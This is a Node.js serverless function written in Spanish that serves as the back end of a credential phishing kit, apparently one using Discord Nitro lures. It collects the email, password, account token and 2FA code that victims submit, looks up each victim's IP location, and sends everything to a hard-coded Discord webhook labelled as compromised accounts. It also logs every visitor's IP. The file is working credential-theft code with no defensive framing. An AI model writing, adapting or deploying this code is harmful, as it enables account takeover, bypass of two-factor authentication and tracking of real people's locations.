import fetch from 'node-fetch';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
      const d = await r.json();
      if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
    } catch(e) {}
    return 'Desconocida';
  };

  // AVISO DE VISITA
  if (action === 'visit') {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar de Visitas',
        embeds: [{
          title: 'Nuevo Visitante',
          color: 0x3498DB,
          fields: [
            { name: 'IP', value: ip, inline: true },
            { name: 'Ubicación', value: loc, inline: true }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // RECIBIR DATOS Y MANDAR A WEBHOOK
  const loc = await getIpInfo();
  const embed = {
    title: '🎣 Cuenta Comprometida (IP del Usuario)',
    color: 0x00FF00,
    fields: [
      { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
      { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
      { name: 'Token Real', value: `\`\`\`${token}\`\`\``, inline: false },
      { name: 'IP del Usuario', value: `${ip} (${loc})`, inline: true }
    ],
    timestamp: new Date().toISOString()
  };

  if (mfaCode) {
    embed.fields.splice(2, 0, { name: 'Código 2FA', value: `\`\`\`${mfaCode}\`\`\``, inline: true });
  }

  await fetch(WEBHOOK_URL, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ username: 'Nitro Logger 🛡️', embeds: [embed] })
  }).catch(() => {});

  return res.status(200).json({ success: true });
}
